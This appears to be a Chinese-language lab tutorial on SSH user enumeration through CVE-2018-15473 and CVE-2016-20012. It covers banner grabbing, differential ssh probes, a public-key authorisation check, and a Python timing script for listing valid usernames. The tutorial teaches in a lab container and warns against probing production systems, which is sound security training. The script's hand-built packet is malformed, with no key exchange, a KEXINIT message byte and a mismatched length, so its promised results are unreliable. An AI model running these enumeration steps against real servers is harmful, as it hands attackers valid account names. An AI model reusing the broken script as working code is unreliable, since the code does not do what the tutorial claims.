SSH 用户枚举：两个 CVE 的实测
========================================

本节导学
----------------------------------------
学完本节，你能用 banner 与脚本判断一台 SSH 服务是否受用户名枚举影响，能读懂 ``ssh -v`` 里的 ``Server accepts key`` 意味着什么，并说清为什么第二个 CVE 上游选择"不修复"。前置是 ssh/ref 里的协议分层概念与 tcp 的连接建立。真实工作中这一页用于拿到第一批有效账号名，为后续口令策略评估提供输入。

能做什么
----------------------------------------
SSH 协议本身把"认证失败"与"用户不存在"设计成应当不可区分，但实现细节会漏出差异。两个经典案例都出在这里：

- CVE-2018-15473：允许客户端通过遍历的方式获取服务端存在的用户名，该漏洞影响 OpenSSH 7.7 及以前的版本。根因是认证流程对"用户不存在"与"用户存在但认证失败"走了不同分支，响应内容或耗时因此不同。
- CVE-2016-20012：允许客户端在只知道公钥信息的情况下，通过 ``SSH_MSG_USERAUTH_REQUEST`` 遍历客户端是否可以通过某个"用户加公钥"的组合登录。由于 OpenSSH 的开发者认为修改相关认证方式会增加客户端读取私钥的频度，因此没有对应进行修复。

判断要点：第一个 CVE 泄露的是"用户名存在与否"，第二个泄露的是"某个公钥是否被授权给某个用户"。两者共同的前提都是"响应可区分"，所以实测的核心永远是找差异：报文不同、错误文本不同、耗时不同。

环境准备
----------------------------------------
一个可控的 SSH 服务（容器最省事）加一个测试账号，绝不要对生产环境做遍历：

::

    docker run -d --name lab-ssh -p PORT:2222 -e USER_NAME=alice -e USER_PASSWORD=TOKEN linuxserver/openssh-server
    sudo apt install -y nmap python3-pip && pip install paramiko
    ssh -V

应看到：``ssh -V`` 打印客户端版本；``nmap -p PORT TARGET`` 显示 open。判读要点：客户端版本与你测的服务端版本无关，判断受影响版本要看服务端 banner。

分步实操
----------------------------------------
第一步：读 banner 判断版本
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：版本决定"可能受哪个 CVE 影响"，这是一切的前提。

::

    nmap -sV -p PORT TARGET
    nc -w 3 TARGET PORT
    ssh -v TARGET -p PORT 2>&1 | head -5

应看到：``nc`` 直接返回 ``SSH-2.0-OpenSSH_7.4`` 一类字符串；``nmap -sV`` 给出 ``OpenSSH 7.4 (protocol 2.0)``。判读要点：banner 可以被伪装或删改，``7.4`` 是常见发行版版本号，不等于官方原始版本；判据是"banner 版本小于 7.8"，而不是某个具体发行版。

第二步：用认证方法探测缩小范围
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先看服务器允许哪些认证方式，决定后面用哪条路径。

::

    nmap -p PORT --script ssh-auth-methods --script-args='ssh.user=alice' TARGET
    ssh -o PreferredAuthentications=none -o StrictHostKeyChecking=no -p PORT alice@TARGET

应看到：``ssh-auth-methods`` 输出 ``publickey``、``password``、``keyboard-interactive``；第二条命令回 ``Permission denied (publickey,password)``。判读要点：只开 ``publickey`` 时口令爆破无效，应转到 CVE-2016-20012 的思路。

第三步：做一次差分探测
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：对"确定存在"与"确定不存在"两个用户名各跑一次，找可区分点。

::

    ssh -o PreferredAuthentications=publickey -o StrictHostKeyChecking=no -o BatchMode=yes -p PORT alice@TARGET
    ssh -o PreferredAuthentications=publickey -o StrictHostKeyChecking=no -o BatchMode=yes -p PORT no-such-user-xyz@TARGET

应看到：两种情况下终端都显示 ``Permission denied (publickey)``，差别在服务端行为与耗时（受影响的版本里"用户不存在"会更早断开或耗时明显更短）。判读要点：只看终端输出通常看不出差别，必须记录耗时或抓包比对断开位置。

第四步：写脚本批量判定
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把"耗时与断开方式"变成可统计的数字，这是枚举的实际做法。

::

    # ssh_enum.py
    import socket, time, sys

    def probe(host, port, user):
        s = socket.create_connection((host, port), timeout=5)
        s.recv(256)                                    # banner
        s.sendall(b'SSH-2.0-Probe\r\n')
        payload = (b'\x00\x00\x00\x34\x05\x14' + user.encode() + b'\x00'
                   b'\x00\x00\x00\x0epublickey\x00\x00\x00\x00'
                   b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
        t0 = time.time()
        s.sendall(payload)
        try:
            data = s.recv(256)
        except socket.timeout:
            data = b''
        dt = time.time() - t0
        s.close()
        return dt, data[:16]

    for u in sys.argv[1:]:
        dt, d = probe('TARGET', PORT, u)
        print(f'{u:16s} {dt*1000:7.1f}ms {d.hex()}')

::

    python3 ssh_enum.py alice no-such-user-xyz root

应看到：有效用户与无效用户的耗时分布分成两簇（受影响的版本里差异常在数毫秒到数十毫秒），首字节报文也不同。判读要点：判据是"两簇是否可分"，而不是"某一次快多少"；每个用户名至少采三次取中位数，并先确认网络抖动本身小于这个差值。

第五步：验证公钥枚举
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：判断某个公钥是否被授权给某个用户，这条路径在只开公钥认证时特别有用。

::

    ssh-keygen -t ed25519 -f probe_key -N '' -C probe
    ssh -v -i probe_key -o PreferredAuthentications=publickey -o IdentitiesOnly=yes \
      -o StrictHostKeyChecking=no -p PORT alice@TARGET 2>&1 | grep -Ei 'offering|accepts key|denied'

应看到：若该公钥被授权，``ssh -v`` 会出现 ``Server accepts key: ...`` 之后再失败于签名校验或登录；未被授权时只有 ``Offering public key: ...`` 与 ``Permission denied``。判读要点：``Server accepts key`` 这一行就是 CVE-2016-20012 的观测点——服务器在收到签名之前就告诉了你"这把钥匙能开这个门"，而攻击者只需要公钥。

验证与判读
----------------------------------------
成功判据：你能给出一份"有效用户名列表"，并且这份列表来自可复现的判据（耗时分簇或报文差异）。失败时先查三件事：

1. 网络抖动是否大于差异（用同一个无效用户名重复测，看噪声底）。
2. 服务端是否启用了限速或 ``MaxStartups`` 控制（大量连接会被随机丢弃，噪声骤增）。
3. banner 版本是否被改写（用抓包核对原始字符串）。

常见坑
----------------------------------------
- 只看终端输出判断用户是否存在：差异在报文与耗时里，不在提示语里。
- 单次采样就下结论：必须重复取中位数，噪声经常盖过信号。
- 对着生产环境跑遍历：会触发限速与告警，也影响正常用户登录。
- 把 banner 版本当唯一依据：发行版会回移补丁，结论要结合实测。
- 认为开了密钥认证就"安全"：公钥枚举仍然泄露授权关系。

练习
----------------------------------------
1. 用 ``nc`` 与 ``nmap -sV`` 各读一次 banner，比较两者给出的信息量。
2. 用同一个无效用户名重复探测 10 次，记录耗时分布，作为噪声底。
3. 对一个有效用户与一个无效用户各测 5 次，判断你的环境能不能区分。
4. 用 ``ssh -v`` 观察 ``Server accepts key`` 出现的时机，说明它泄露了什么。
5. 组合题：某服务只开放公钥认证且 banner 为 7.4，说明你会按什么顺序做枚举、如何确认结果可信、以及管理员能用哪三招降低可得信息。

小结
----------------------------------------
两个 CVE 都源于"认证失败本应不可区分"，一个泄露用户名，一个泄露授权关系。判据是耗时与报文的可分性，动作是先读 banner 再差分采样。

参考链接
----------------------------------------
- `CVE-2018-15473 OpenSSH user enumeration <https://nvd.nist.gov/vuln/detail/CVE-2018-15473>`_
- `CVE-2016-20012 OpenSSH publickey information leak <https://nvd.nist.gov/vuln/detail/CVE-2016-20012>`_
- `OpenSSH Portable pull request 270 <https://github.com/openssh/openssh-portable/pull/270>`_
- `RFC 4252 The Secure Shell (SSH) Authentication Protocol <https://www.rfc-editor.org/rfc/rfc4252>`_